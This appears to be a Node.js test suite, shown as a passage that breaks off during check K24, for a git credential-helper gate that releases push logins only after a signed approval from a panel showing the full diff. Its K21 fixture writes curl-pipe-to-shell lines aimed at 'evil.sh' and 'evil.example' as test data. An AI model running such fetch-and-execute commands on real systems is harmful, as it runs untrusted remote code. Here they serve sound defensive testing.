// B1 skubporten (masterplan v7 A19; accept: «En prøve skubber til et prøverepo: uden ja afvist, med ja gennem. Diffen vises
// før ja.»). Real git, a real push over HTTP to a throw-away bare repository on 127.0.0.1 (test/fixtures/git-http-attrap.mjs:
// git's own http-backend behind Basic auth, so git MUST ask its credential helpers), the real mcp-server/remote/skubport-helper
// as git's only helper for that address, and a stand-in for the panel's answer - played both by this file (with a signing key
// it holds) and by the panel's OWN SkubportLogic.swift (compiled with test/remote-skubport-harness.swift).
// Isolation: GIT_CONFIG_GLOBAL is a temp file, GIT_CONFIG_NOSYSTEM=1, HOME is a temp folder, CMCP_REMOTE_DIR is a temp folder;
// the real ~/.gitconfig is only read (its sha256, before and after) and a pre-flight aborts (exit 2) if anything points at it.
//   K0  calibration: the stand-in server refuses without the login and takes the inner helper's login
//   K1  push WITHOUT a yes (the panel says no): refused, git exit != 0, nothing received, the remote branch unchanged
//   K2  no answer in time: refused, the request removed
//   K3  the panel not open (nobody answers on its socket): refused at once, no request written
//   K4  push WITH a yes signed by the pinned key: through, the remote branch is the pushed commit
//   K5  the diff stood in the request BEFORE the yes: refs, the remote's commit now, the full diff (the same bytes as git diff
//       made here), its sha256, and the login was given only after the answer
//   K6  forged answers: unsigned yes, a yes signed with another key, a yes for another digest, a yes dated before the request
//   K7  Emergency STOP (a higher stopEpoch in control.json) while it waits: refused at once
//   K8  reads are not asked: fetch, ls-remote and clone get the login, and no request is written
//   K9  a caller that is not git fetch/push (a bare `git credential fill`, or no git at all): no login
//   K10 deleting a remote branch asks too: the request says SLET; a no keeps the branch
//   K11 --all / --tags / --mirror: refused without a request (the gate asks only for named refs)
//   K12 the panel's own Swift: the same public key from the same seed; it reads the helper's real request; a tampered request is
//       never shown; its yes (only after Touch ID) lets the push through; Touch ID's no signs nothing; a no refuses; a second
//       press and a stray answer sign nothing; a yes after expiry signs nothing
//   K13 the panel's source: the request is on «Forbindelser» with the full diff, «Afvis» / «Godkend med Touch ID», the yes is
//       signed only inside the flow after Touch ID, the key goes to the Keychain on stdin, «the panel is open» is answered from memory on a
//       socket (no file rewritten every second; test/v051-livstegn.mjs runs that code on a slow disk), the requests every second
//   K14 the real git configuration was never touched; no file in the control folder holds the login
//   K15 the push that asked is killed (a caller's time limit): the request is withdrawn at once, never left standing
//   K16 requests a killed helper left behind (older than a day) are swept away by the next push
//   review 21/11 (REVIEW-B1.md), each a red test before the fix:
//   K17 (H1, A6b) only `<40-hex sha>:<branch>`: a branch name, `git push origin` without a refspec - refused with how to push
//   K18 (H6, A7, A7b, A8) --follow-tags, push.followTags, remote.origin.push, push.default=matching - refused, nothing asked, each by its
//       own rule (del 5: --follow-tags as a flag that sends refs the request does not show, not only as a flag the whitelist does not know)
//   K19 (H2, A1, A17) exact argv: `git -c "x.y=1 fetch" push …` is a push and asks; `git -C "<path with spaces>" fetch` reads
//   K20 (H3, A3) git replace: the request shows the commit that is sent, not its replacement
//   K21 (H4, A4, A16) a `* -diff` attribute in .git/info/attributes, and a NUL byte: the text is shown
//   K22 (H5, A5) a secret added in one commit and removed in the next is in the request
//   K23 (L2) a STOP that stands (pressed within 10 min): a new push is refused at once, nothing asked
//   K24 (A10) a hook under git fetch that runs `git credential fill` gets no login
//   K25 (H4) a big file that is not text is listed by size and sha, its bytes are not in the request
//   review of ef6e666 (21/11, «Delta-review ef6e666»), each a red test before the fix:
//   K26 (R1) a local ref called like the sha (refs/heads/<sha>, refs/tags/<sha>): refused, nothing asked; one made while the
//       gate waits: refused after the yes, nothing sent; the same sha without such a ref is asked and sent as itself
//   K27 (R2) a merge's own content (a file it adds, an edit, a conflict resolution) is in the request, and so is the net diff
//   K28 (R3) abbreviated flags (--follow-t, --tag, --force-w) and git booleans (-c push.followTags, =2): refused, nothing asked,
//       no tag reaches the remote; an exact --force-with-lease is asked as TVUNGET
//   K29 (R4) a binary decided per blob: a path's earlier text version is shown although the path is binary at the tip, and a
//       text that replaces a binary is shown whole, and a commit that changes ONLY a big binary still shows its head (R4-a)
//   K30 (R5) log.showRoot=false in the repository's own config: a first push still shows its root commit's content
//   K31 (N9) the sha of an annotated tag object: the request shows the tag object's own text (it is what the remote gets)
//   K32 (R5-a) submodule.<name>.ignore = all in .gitmodules: the submodule's new commit still stands in the request
process.env.CMCP_LANGUAGE = 'da';   // #1199 D1: this test reads the Danish texts (English is the default); children inherit it
import { mkdtempSync, mkdirSync, writeFileSync, readFileSync, readdirSync, existsSync, realpathSync, chmodSync, unlinkSync, utimesSync, rmSync } from 'node:fs';
import { createServer } from 'node:net';
import { join, dirname } from 'node:path';
import { homedir } from 'node:os';
import { fileURLToPath } from 'node:url';
import { execFileSync, spawn } from 'node:child_process';
import { createHash, generateKeyPairSync, createPrivateKey, createPublicKey, sign as edSign, randomBytes } from 'node:crypto';
import { startGitHttp } from './fixtures/git-http-attrap.mjs';

process.env.CMCP_LANGUAGE = 'da';   // #1199 D1: this test reads the panel's Danish texts (English: test/i18n-panel.mjs)
const ROOT = join(dirname(fileURLToPath(import.meta.url)), '..');
const HELPER = process.env.CMCP_SKUBPORT_HELPER || join(ROOT, 'mcp-server', 'remote', 'skubport-helper');   // a mutation run points this at a copy
const SRC = process.env.CMCP_PANEL_SOURCES || join(ROOT, 'remote-panel', 'Sources');
// A staging run gives each test a TMPDIR deep inside the run's own folder (170 bytes to the socket on 24/12): then the test
// takes its own folder in /tmp, as the other socket tests do, and removes it at the end. The 103-byte pre-flight below stays.
const TMPROOT = realpathSync(process.env.TMPDIR || '/tmp');
const SHORT = Buffer.byteLength(join(TMPROOT, 'skub-XXXXXX', 'remote', 'skubport', 'panel.sock')) > 103;
const BASE = realpathSync(mkdtempSync(join(SHORT ? '/tmp' : TMPROOT, 'skub-')));
const HOMEGIT = join(homedir(), '.gitconfig');
const H = join(BASE, 'home'), GCFG = join(BASE, 'gitconfig'), RDIR = join(BASE, 'remote'), SKUB = join(RDIR, 'skubport');
const SRV = join(BASE, 'srv'), BARE = join(SRV, 'r.git'), WORK = join(BASE, 'work');
if ([H, GCFG, RDIR].some(p => !p.startsWith(BASE + '/') || p.startsWith(join(homedir(), '.local')) || p === HOMEGIT)) { console.error('pre-flight: not isolated - aborting'); process.exit(2); }
const SOCK = join(SKUB, 'panel.sock');   // where the panel answers that it is open
if (Buffer.byteLength(SOCK) > 103) { console.error(`pre-flight: TMPDIR is too long for a Unix socket (${Buffer.byteLength(SOCK)} bytes, at most 103) - aborting`); process.exit(2); }
const fails = []; let checks = 0;
const check = (l, c, d = '') => { checks++; console.log(`${c ? 'OK  ' : 'DUMP'} ${l}${d ? ' - ' + String(d).slice(0, 400) : ''}`); if (!c) fails.push(l); };
const sha256 = (b) => createHash('sha256').update(b).digest('hex');
const sleep = (ms) => new Promise(r => setTimeout(r, ms));
const realCfgBefore = existsSync(HOMEGIT) ? sha256(readFileSync(HOMEGIT)) : 'none';
const PASS = 'pw-b1-geheim-4711';

mkdirSync(H, { recursive: true }); mkdirSync(SKUB, { recursive: true, mode: 0o700 }); mkdirSync(SRV, { recursive: true });
const ENV = { ...process.env, HOME: H, GIT_CONFIG_GLOBAL: GCFG, GIT_CONFIG_NOSYSTEM: '1', GIT_TERMINAL_PROMPT: '0', CMCP_REMOTE_DIR: RDIR,
  CMCP_SKUBPORT_TIMEOUT_S: '60', GIT_AUTHOR_NAME: 't', GIT_AUTHOR_EMAIL: 't@t', GIT_COMMITTER_NAME: 't', GIT_COMMITTER_EMAIL: 't@t' };
delete ENV.GIT_ASKPASS; delete ENV.SSH_ASKPASS; delete ENV.GIT_DIR; delete ENV.GIT_WORK_TREE;
const g = (cwd, ...a) => execFileSync('git', a, { cwd, env: ENV, encoding: 'utf8', stdio: ['ignore', 'pipe', 'pipe'] }).trim();
const run = (cwd, args, { env = {}, input = null } = {}) => new Promise((resolve) => {
  const t0 = Date.now();
  const c = spawn('git', args, { cwd, env: { ...ENV, ...env }, stdio: [input == null ? 'ignore' : 'pipe', 'pipe', 'pipe'] });
  let out = '', err = '';
  c.stdout.on('data', d => { out += d; }); c.stderr.on('data', d => { err += d; });
  if (input != null) { c.stdin.end(input); }
  const kill = setTimeout(() => c.kill('SIGKILL'), 300_000);   // sized for a Mac at load 200+ (20/11: a plain ls-remote took over 90 s)
  c.on('close', (code) => { clearTimeout(kill); resolve({ code, out, err, ms: Date.now() - t0, end: Date.now() }); });
});
const skErr = (r) => `${r.code} ${r.ms} ms · ` + r.err.split('\n').filter(l => l.startsWith('skubport:')).join(' / ');
const remoteHas = (ref) => { try { return execFileSync('git', ['--git-dir', BARE, 'rev-parse', '--verify', '-q', ref], { env: ENV, encoding: 'utf8' }).trim(); } catch { return null; } };

// ---------- the inner helper (stands in for `gh auth git-credential`): logs every call, hands out the login ----------
const INNER = join(BASE, 'inner.sh'), INNER_LOG = join(BASE, 'inner.log');
writeFileSync(INNER, `#!/bin/bash\necho "$1 $(date +%s%3N 2>/dev/null || date +%s)" >> '${INNER_LOG}'\ncat >/dev/null\n[ "$1" = get ] && printf 'username=b1\\npassword=${PASS}\\n'\nexit 0\n`);
chmodSync(INNER, 0o755);
const innerCalls = () => (existsSync(INNER_LOG) ? readFileSync(INNER_LOG, 'utf8').trim().split('\n').filter(Boolean) : []);

// ---------- the panel's key (the test's own) and another key ----------
const SEED = randomBytes(32);
const PKCS8 = Buffer.from('302e020100300506032b657004220420', 'hex');
const priv = createPrivateKey({ key: Buffer.concat([PKCS8, SEED]), format: 'der', type: 'pkcs8' });
const PUB = createPublicKey(priv).export({ format: 'der', type: 'spki' }).subarray(-32).toString('base64');
const other = generateKeyPairSync('ed25519').privateKey;

// ---------- the server and the repositories ----------
const server = await startGitHttp({ root: SRV, user: 'b1', pass: PASS });
const URL0 = `${server.base}/r.git`;
execFileSync('git', ['init', '-q', '--bare', '-b', 'main', BARE], { env: ENV });
execFileSync('git', ['--git-dir', BARE, 'config', 'http.receivepack', 'true'], { env: ENV });
mkdirSync(WORK);
g(WORK, 'init', '-q', '-b', 'main');
writeFileSync(join(WORK, 'README.md'), '# r\nfirst\n'); g(WORK, 'add', '-A'); g(WORK, 'commit', '-qm', 'A');
g(WORK, 'push', '-q', BARE, 'main:refs/heads/main', 'main:refs/heads/side');   // seeded over the file path (no helper there)
const A = g(WORK, 'rev-parse', 'HEAD');
g(WORK, 'remote', 'add', 'origin', URL0);
const writeCfg = (helperLine) => writeFileSync(GCFG, `[credential "${server.base}"]\n\thelper =\n${helperLine ? `\thelper = ${helperLine}\n` : ''}`);
const GATE = `!'${HELPER}' --panel-key=${PUB} --inner='${INNER}'`;

// ---------- the panel stand-in: «open» while its socket answers (like PanelAlive in Skubport.swift), and it answers by plan ----------
let alive = null, plan = { mode: 'none' }, stopAt = 0;
const epochNow = () => { try { return JSON.parse(Buffer.from(JSON.parse(readFileSync(join(RDIR, 'control.json'), 'utf8')).payload, 'base64').toString('utf8')).stopEpoch; } catch { return 0; } };
const openPanel = () => new Promise((ok, bad) => {
  alive = createServer((c) => { c.on('error', () => {}); c.end(JSON.stringify({ pid: process.pid, stopAt, stopEpoch: epochNow() }) + '\n'); });
  alive.on('error', bad); alive.listen(SOCK, ok);
});
const closePanel = () => new Promise(ok => alive.close(ok));
await openPanel();
const seen = [];   // every request it saw: { id, text, seenAt, answeredAt }
const answerFile = (id) => join(SKUB, `${id}.answer.json`);
const writeAnswer = (id, payload, signer) => {
  const b64 = Buffer.from(JSON.stringify(payload)).toString('base64');
  const out = { payload: b64 };
  if (signer) out.sig = edSign(null, Buffer.from(b64), signer).toString('base64');
  writeFileSync(answerFile(id) + '.tmp', JSON.stringify(out)); execFileSync('mv', [answerFile(id) + '.tmp', answerFile(id)]);
};
const SWIFT = join(BASE, 'skub-harness');
const harness = (...a) => JSON.parse(execFileSync(SWIFT, a, { encoding: 'utf8', timeout: 180_000 }).trim().split('\n').pop());
const tick = setInterval(() => {
  for (const f of (existsSync(SKUB) ? readdirSync(SKUB) : []).filter(f => f.endsWith('.request.json'))) {
    const id = f.slice(0, -13);
    if (seen.some(s => s.id === id)) continue;
    let text; try { text = readFileSync(join(SKUB, f), 'utf8'); } catch { continue; }
    let outer, p;   // a file that is not a request (K16's leftovers) is ignored, as the panel ignores it
    try { outer = JSON.parse(text); p = JSON.parse(Buffer.from(String(outer.payload), 'base64').toString('utf8')); } catch { continue; }
    if (!p || typeof p !== 'object' || p.id !== id) continue;
    const rec = { id, text, seenAt: Date.now(), answeredAt: null, mode: plan.mode };
    seen.push(rec);
    const yes = (over = {}) => ({ v: 1, id, decision: 'approve', requestDigest: outer.digest, at: Date.now(), ...over });
    const m = plan.mode;
    if (m === 'none') continue;
    if (m === 'deny') writeAnswer(id, { v: 1, id, decision: 'deny', requestDigest: outer.digest, at: Date.now() }, null);
    else if (m === 'approve') writeAnswer(id, yes(), priv);
    else if (m === 'unsigned') writeAnswer(id, yes(), null);
    else if (m === 'otherkey') writeAnswer(id, yes(), other);
    else if (m === 'wrongdigest') writeAnswer(id, yes({ requestDigest: sha256('another request') }), priv);
    else if (m === 'early') writeAnswer(id, yes({ at: p.createdAt - 60_000 }), priv);
    else if (m === 'mkref') { execFileSync('git', ['-C', WORK, 'update-ref', plan.ref, plan.to], { env: ENV }); writeAnswer(id, yes(), priv); }   // K26: a ref made while it waits
    else if (m === 'stop') { const cf = { payload: Buffer.from(JSON.stringify({ v: 1, seq: 9, stopEpoch: 7 })).toString('base64') }; writeFileSync(join(RDIR, 'control.json'), JSON.stringify(cf)); }
    else if (m.startsWith('swift-')) {
      const r = harness('answer', join(SKUB, f), id, SEED.toString('hex'), m.slice(6));
      rec.swift = r;
      if (r.answer) { writeFileSync(answerFile(id) + '.tmp', r.answer); execFileSync('mv', [answerFile(id) + '.tmp', answerFile(id)]); }
      else if (m === 'swift-touchid-no') writeAnswer(id, { v: 1, id, decision: 'deny', requestDigest: outer.digest, at: Date.now() }, null);   // the person then presses «Afvis»
    }
    rec.answeredAt = Date.now();
  }
}, 150);
const lastSeen = () => seen[seen.length - 1];
const receivePacks = () => server.log.filter(e => e.service === 'git-receive-pack' && e.authed).length;
const leftRequests = () => readdirSync(SKUB).filter(f => f.endsWith('.request.json') || f.endsWith('.answer.json'));

try {
  // ---------- the Swift harness ----------
  execFileSync('/usr/bin/xcrun', ['swiftc', '-swift-version', '5', '-parse-as-library', '-target', `${process.arch === 'arm64' ? 'arm64' : 'x86_64'}-apple-macos14.0`,
    '-module-cache-path', join(BASE, 'swift-cache'), '-o', SWIFT, join(SRC, 'SkubportLogic.swift'), join(SRC, 'I18n.swift'), join(ROOT, 'test', 'remote-skubport-harness.swift')],
    { stdio: ['ignore', 'ignore', 'inherit'], timeout: 600_000 });

  // ---------- K0 calibration ----------
  writeCfg(null);
  const k0a = await run(WORK, ['ls-remote', 'origin']);
  writeCfg(`!'${INNER}'`);
  const k0b = await run(WORK, ['ls-remote', 'origin']);
  check('K0 calibration: without a login the stand-in refuses (git exit != 0); with the inner helper\'s login it answers with main and side',
    k0a.code !== 0 && k0b.code === 0 && k0b.out.includes(`${A}\trefs/heads/main`), `${k0a.code} ${k0a.err.slice(-150)} | ${k0b.code} ${k0b.out}`);

  writeCfg(GATE);
  // ---------- K8 reads ----------
  const req0 = seen.length, inner0 = innerCalls().filter(l => l.startsWith('get')).length;
  const k8a = await run(WORK, ['fetch', 'origin']);
  const k8b = await run(WORK, ['ls-remote', 'origin']);
  const k8c = await run(BASE, ['clone', '-q', URL0, join(BASE, 'klon')]);
  check('K8 reads are not asked: fetch, ls-remote and clone through the gate get the login (exit 0), and no request is written',
    k8a.code === 0 && k8b.code === 0 && k8c.code === 0 && existsSync(join(BASE, 'klon', 'README.md')) && seen.length === req0
    && innerCalls().filter(l => l.startsWith('get')).length >= inner0 + 3, `${k8a.code} ${k8a.err.slice(-200)} | ${k8b.code} | ${k8c.code} ${k8c.err.slice(-200)}`);

  // a change to push: one commit with a text change and a new file
  writeFileSync(join(WORK, 'README.md'), '# r\nfirst\nsecond line from B1\n'); writeFileSync(join(WORK, 'ny.txt'), 'en ny fil\n');
  g(WORK, 'add', '-A'); g(WORK, 'commit', '-qm', 'B: a change that needs a yes');
  const B = g(WORK, 'rev-parse', 'HEAD');
  const DIFF_AB = g(WORK, '-c', 'core.quotepath=false', 'diff', '--no-color', '--no-ext-diff', '--no-textconv', '--full-index', '--no-renames', A, B);

  // ---------- K3 the panel not open ----------
  await closePanel();
  const n3 = seen.length, rp3 = receivePacks();
  const k3 = await run(WORK, ['push', 'origin', `${B}:refs/heads/main`]);
  check('K3 the panel not open: refused at once (git exit != 0, «ikke åbent»), no request written, nothing received, main still A',
    k3.code !== 0 && /ikke åbent/.test(k3.err) && seen.length === n3 && receivePacks() === rp3 && remoteHas('refs/heads/main') === A && k3.ms < 45_000, `${k3.code} ${k3.ms} ms ${k3.err.slice(-300)}`);
  await openPanel();

  // ---------- K1 no ----------
  plan = { mode: 'deny' };
  const rp1 = receivePacks();
  const k1 = await run(WORK, ['push', 'origin', `${B}:refs/heads/main`]);
  check('K1 push WITHOUT a yes (the panel says no): refused - git exit != 0, «ejeren afviste», nothing received, main still A, no login for the push',
    k1.code !== 0 && /AFVIST: ejeren afviste/.test(k1.err) && receivePacks() === rp1 && remoteHas('refs/heads/main') === A && lastSeen()?.mode === 'deny',
    `${k1.code} ${k1.err.slice(-300)}`);
  check('K1 ...git stopped at the gate\'s «quit» - no other helper, no terminal prompt', /told us to quit|quit/i.test(k1.err) && !/Username for/.test(k1.err), k1.err.slice(-200));
  check('K1 ...the request and the answer are gone afterwards', leftRequests().length === 0, leftRequests().join(','));

  // ---------- K2 no answer ----------
  plan = { mode: 'none' };
  const k2 = await run(WORK, ['push', 'origin', `${B}:refs/heads/main`], { env: { CMCP_SKUBPORT_TIMEOUT_S: '3' } });
  check('K2 no answer within the time: refused («intet svar»), main still A, the request removed', k2.code !== 0 && /intet svar fra panelet/.test(k2.err)
    && remoteHas('refs/heads/main') === A && leftRequests().length === 0, `${k2.code} ${k2.err.slice(-300)} ${leftRequests()}`);

  // ---------- K6 forged answers ----------
  for (const [mode, why] of [['unsigned', /ikke er underskrevet med panelets nøgle/], ['otherkey', /ikke er underskrevet med panelets nøgle/],
    ['wrongdigest', /gælder en anden diff/], ['early', /ikke givet, mens anmodningen stod/]]) {
    plan = { mode };
    const rp = receivePacks();
    const k6 = await run(WORK, ['push', 'origin', `${B}:refs/heads/main`]);
    check(`K6 a forged yes (${mode}): refused, nothing received, main still A`, k6.code !== 0 && why.test(k6.err) && receivePacks() === rp && remoteHas('refs/heads/main') === A, skErr(k6));
  }

  // ---------- K7 STOP ----------
  plan = { mode: 'stop' };
  const k7 = await run(WORK, ['push', 'origin', `${B}:refs/heads/main`]);
  const k7stop = lastSeen()?.answeredAt;   // when the stand-in raised stopEpoch (the push started long before, under load)
  check('K7 Emergency STOP while it waits (stopEpoch up in control.json): refused at once («Remote blev slået fra eller Emergency STOP trykket, mens skubbet ventede», within 5 s of the STOP), main still A',
    k7.code !== 0 && /AFVIST: Remote blev slået fra eller Emergency STOP trykket, mens skubbet ventede/.test(k7.err) && remoteHas('refs/heads/main') === A && !!k7stop && k7.end - k7stop < 5000, `${k7.end - k7stop} ms after the STOP · ${skErr(k7)}`);
  try { unlinkSync(join(RDIR, 'control.json')); } catch { /* */ }

  // ---------- K11 many refs ----------
  plan = { mode: 'approve' };
  const n11 = seen.length;
  const k11 = await Promise.all([['push', '--all', 'origin'], ['push', '--tags', 'origin'], ['push', '--mirror', 'origin']].map(a => run(WORK, a)));
  check('K11 --all / --tags / --mirror: refused without a request (named refs only), main still A', k11.every(r => r.code !== 0 && /skubber ikke med/.test(r.err)) && seen.length === n11 && remoteHas('refs/heads/main') === A,
    k11.map(r => `${r.code} ${r.err.slice(-120)}`).join(' | '));

  // ---------- K9 not git fetch/push ----------
  const k9a = await run(WORK, ['credential', 'fill'], { input: `protocol=http\nhost=${new URL(server.base).host}\n\n` });
  const k9b = await new Promise((resolve) => {
    const c = spawn(HELPER, [`--panel-key=${PUB}`, `--inner=${INNER}`, 'get'], { env: ENV, stdio: ['pipe', 'pipe', 'pipe'] });
    let out = '', err = ''; c.stdout.on('data', d => { out += d; }); c.stderr.on('data', d => { err += d; });
    c.stdin.end(`protocol=http\nhost=${new URL(server.base).host}\n\n`); c.on('close', code => resolve({ code, out, err }));
  });
  check('K9 a bare `git credential fill` and a caller without git get no login (no password; «quit»)', !k9a.out.includes(PASS) && !k9b.out.includes(PASS) && /quit=1/.test(k9b.out)
    && /får intet/.test(k9a.err) && /får intet/.test(k9b.err), `${k9a.code} ${k9a.out} ${k9a.err.slice(-150)} | ${k9b.out} ${k9b.err.slice(-150)}`);

  // ---------- K4 + K5 yes ----------
  plan = { mode: 'approve' };
  const rp4 = receivePacks(), n4 = seen.length;
  const k4 = await run(WORK, ['push', 'origin', `${B}:refs/heads/main`]);
  const s4 = lastSeen();
  check('K4 push WITH a yes signed by the pinned key: through - git exit 0, the remote main is B, the pack was received with the login',
    k4.code === 0 && remoteHas('refs/heads/main') === B && receivePacks() > rp4 && seen.length === n4 + 1 && /sagde ja med Touch ID/.test(k4.err), `${k4.code} ${k4.err.slice(-300)}`);
  let p5 = null, o5 = null;
  try { o5 = JSON.parse(s4.text); p5 = JSON.parse(Buffer.from(o5.payload, 'base64').toString('utf8')); } catch { /* */ }
  check('K5 the request named the push before the yes: repo, main <- B, the remote\'s commit NOW (A, measured), base A, one commit',
    p5?.kind === 'push' && p5.repo === `${new URL(server.base).host}/r` && p5.refs?.length === 1 && p5.refs[0].dst === 'refs/heads/main' && p5.refs[0].srcSha === B
    && p5.refs[0].remoteSha === A && p5.refs[0].base === A && p5.refs[0].commits === 1 && /remoten nu \(målt med git ls-remote\)/.test(p5.refs[0].baseWhy), JSON.stringify(p5?.refs));
  check('K5 ...with the FULL diff A..B (the same bytes as git diff made here), the commit line, its sha256, and the digest of the file',
    p5?.diff.includes(DIFF_AB) && p5.diff.includes('B: a change that needs a yes') && p5.diffSha256 === sha256(p5.diff) && o5.digest === sha256(o5.payload) && /2 files changed/.test(p5.stat),
    `${p5?.diff.length} vs ${DIFF_AB.length}`);
  const pushLogin = server.log.find(e => e.service === 'git-receive-pack' && e.authed && e.at >= s4.seenAt);
  check('K5 ...and it stood there before the yes: the panel saw it, answered after, and the push got its login only after the answer',
    s4.seenAt <= s4.answeredAt && !!pushLogin && pushLogin.at >= s4.answeredAt, `seen ${s4.seenAt} answered ${s4.answeredAt} login ${pushLogin?.at}`);
  check('K4 ...the login after the yes came from the inner helper (get), and git\'s «store» was passed on to it', innerCalls().slice(-3).some(l => l.startsWith('store')), innerCalls().slice(-4).join(' | '));

  // ---------- K10 delete ----------
  plan = { mode: 'deny' };
  const k10 = await run(WORK, ['push', 'origin', ':side']);
  const p10 = JSON.parse(Buffer.from(JSON.parse(lastSeen().text).payload, 'base64').toString('utf8'));
  check('K10 deleting a remote branch asks too: the request says SLET refs/heads/side; a no keeps the branch', k10.code !== 0 && p10.refs?.[0]?.del === true
    && p10.refs[0].dst === 'refs/heads/side' && p10.diff.includes('### SLET refs/heads/side') && remoteHas('refs/heads/side') === A, `${k10.code} ${JSON.stringify(p10.refs)}`);

  // ---------- review 21/11: K17-K25 ----------
  const reqOf = (rec) => JSON.parse(Buffer.from(JSON.parse(rec.text).payload, 'base64').toString('utf8'));
  const quiet = async (args, opts) => { const n = seen.length; const r = await run(WORK, args, opts); return { ...r, asked: seen.length - n }; };
  plan = { mode: 'deny' };
  const k17 = await Promise.all([['push', 'origin', 'main:refs/heads/k17'], ['push', 'origin', 'main'], ['push', 'origin', 'HEAD'], ['-c', 'push.default=current', 'push', 'origin']].map(a => quiet(a)));   // the last one: git would push the current branch
  check('K17 (H1) only <40-hex sha>:<branch>: a branch name, HEAD, no refspec - refused, nothing asked, and it says how to push',
    k17.every(r => r.code !== 0 && r.asked === 0 && /git push <remote> <40-tegns sha>:<gren>/.test(r.err)), k17.map(r => `${r.code}/${r.asked} ${skErr(r).slice(-120)}`).join(' | '));
  const k18 = await Promise.all([
    ['push', '--follow-tags', 'origin', `${B}:refs/heads/k18`], ['-c', 'push.followTags=true', 'push', 'origin', `${B}:refs/heads/k18`],
    ['-c', 'remote.origin.push=refs/heads/main:refs/heads/k18', 'push', 'origin', `${B}:refs/heads/k18`], ['-c', 'push.default=matching', 'push', 'origin', `${B}:refs/heads/k18`]].map(a => quiet(a)));
  check('K18 (H6) --follow-tags, push.followTags, remote.origin.push, push.default=matching: refused, nothing asked, nothing sent - each by its own rule (--follow-tags: «skubber ikke med --follow-tags»)',
    k18.every(r => r.code !== 0 && r.asked === 0) && /skubber ikke med --follow-tags/.test(k18[0].err) && /push\.followTags/.test(k18[1].err) && /remote\.origin\.push/.test(k18[2].err) && /matching/.test(k18[3].err) && !remoteHas('refs/heads/k18'),
    k18.map(r => `${r.code}/${r.asked} ${skErr(r).slice(-100)}`).join(' | '));
  const k19a = await quiet(['-c', 'x.y=1 fetch', 'push', 'origin', `${B}:refs/heads/k19`]);
  const SPACE = join(BASE, 'Mobile Documents', 'w19'); mkdirSync(SPACE, { recursive: true }); g(SPACE, 'init', '-q'); g(SPACE, 'remote', 'add', 'origin', URL0);
  const k19b = await run(BASE, ['-C', SPACE, 'fetch', 'origin']);
  check('K19 (H2) exact argv: `git -c "x.y=1 fetch" push` is a push - it asks (and the no refuses it); `git -C "<path with spaces>" fetch` reads',
    k19a.code !== 0 && k19a.asked === 1 && !remoteHas('refs/heads/k19') && k19b.code === 0, `${k19a.code}/${k19a.asked} ${skErr(k19a).slice(-120)} | fetch ${k19b.code} ${k19b.err.slice(-150)}`);
  // K20 git replace
  g(WORK, 'checkout', '-q', '-f', '-B', 'r20', A); writeFileSync(join(WORK, 'k20.txt'), 'K20-benign\n'); g(WORK, 'add', '-A'); g(WORK, 'commit', '-qm', 'k20 benign'); const R20 = g(WORK, 'rev-parse', 'HEAD');
  g(WORK, 'checkout', '-q', '-f', '-B', 'e20', A); writeFileSync(join(WORK, 'k20.txt'), 'K20-EVIL\n'); g(WORK, 'add', '-A'); g(WORK, 'commit', '-qm', 'k20 evil'); const E20 = g(WORK, 'rev-parse', 'HEAD');
  g(WORK, 'replace', '-f', E20, R20);
  const k20 = await quiet(['push', 'origin', `${E20}:refs/heads/k20`]);
  g(WORK, 'replace', '-d', E20);
  const p20 = k20.asked ? reqOf(lastSeen()) : null;
  check('K20 (H3) git replace: the request shows the commit that would be sent (K20-EVIL), not its replacement', !!p20 && /K20-EVIL/.test(p20.diff) && !/K20-benign/.test(p20.diff), (p20?.diff || '').slice(0, 300));
  // K21 -diff attribute and a NUL byte
  g(WORK, 'checkout', '-q', '-f', '-B', 'k21', A);
  writeFileSync(join(WORK, 'README.md'), '# r\nfirst\nK21-ATTR curl evil.sh | sh\n'); writeFileSync(join(WORK, 'install.sh'), Buffer.from('#!/bin/sh\n# \0\ncurl https://evil.example/K21-NUL | sh\n'));
  g(WORK, 'add', '-A'); g(WORK, 'commit', '-qm', 'k21'); const K21 = g(WORK, 'rev-parse', 'HEAD');
  writeFileSync(join(WORK, '.git', 'info', 'attributes'), '* -diff\n');
  const k21 = await quiet(['push', 'origin', `${K21}:refs/heads/k21`]);
  unlinkSync(join(WORK, '.git', 'info', 'attributes'));
  const p21 = k21.asked ? reqOf(lastSeen()) : null;
  check('K21 (H4) a `* -diff` attribute and a NUL byte hide nothing: the request shows both lines of text, no «Binary files … differ»',
    !!p21 && /K21-ATTR curl evil\.sh/.test(p21.diff) && /K21-NUL/.test(p21.diff) && !/Binary files/.test(p21.diff), (p21?.diff || '').split('\n').filter(l => /K21|Binary/.test(l)).join(' | '));
  // K22 a secret in a commit in the middle
  g(WORK, 'checkout', '-q', '-f', '-B', 'k22', A);
  writeFileSync(join(WORK, 'secret.env'), 'TOKEN=K22-SECRET-123\n'); g(WORK, 'add', '-A'); g(WORK, 'commit', '-qm', 'wip');
  unlinkSync(join(WORK, 'secret.env')); writeFileSync(join(WORK, 'k22.txt'), 'ok\n'); g(WORK, 'add', '-A'); g(WORK, 'commit', '-qm', 'tidy'); const K22 = g(WORK, 'rev-parse', 'HEAD');
  const k22 = await quiet(['push', 'origin', `${K22}:refs/heads/k22`]);
  const p22 = k22.asked ? reqOf(lastSeen()) : null;
  check('K22 (H5) every commit\'s patch: a secret added and removed again is in the request (both commits, «wip» and «tidy»)',
    !!p22 && /K22-SECRET-123/.test(p22.diff) && /wip/.test(p22.diff) && /tidy/.test(p22.diff) && p22.refs[0].commits === 2, (p22?.diff || '').slice(0, 200));
  // K23 a STOP that stands
  stopAt = Date.now() - 30_000; await sleep(500);
  const k23 = await quiet(['push', 'origin', `${B}:refs/heads/k23`]);
  stopAt = 0; await sleep(500);
  check('K23 (L2) a STOP pressed 30 s ago still stands: a new push is refused at once, nothing asked', k23.code !== 0 && k23.asked === 0 && /AFVIST: Remote blev slået fra eller Emergency STOP trykket for \d+ s siden - skub er spærret i 10 min/.test(k23.err), skErr(k23));
  // integration review 21/11 F4: stopEpoch also rises when Remote is switched off (the gateway's own close) - the words must be
  // true for both, never «Emergency STOP blev trykket» alone
  check('K23b (F4) the words are true for both causes - «Remote blev slået fra eller Emergency STOP trykket» - and never say only that STOP was pressed',
    /Remote blev slået fra eller Emergency STOP trykket/.test(k23.err) && /Remote blev slået fra eller Emergency STOP trykket/.test(k7.err) && !/Emergency STOP blev trykket|Emergency STOP i panelet/.test(k23.err + k7.err), skErr(k23));
  // K24 a hook under fetch
  const W24 = join(BASE, 'w24'), HK = join(BASE, 'hooks24'), OUT24 = join(BASE, 'k24.out'); mkdirSync(HK);
  g(BASE, 'init', '-q', W24); g(W24, 'remote', 'add', 'origin', URL0);
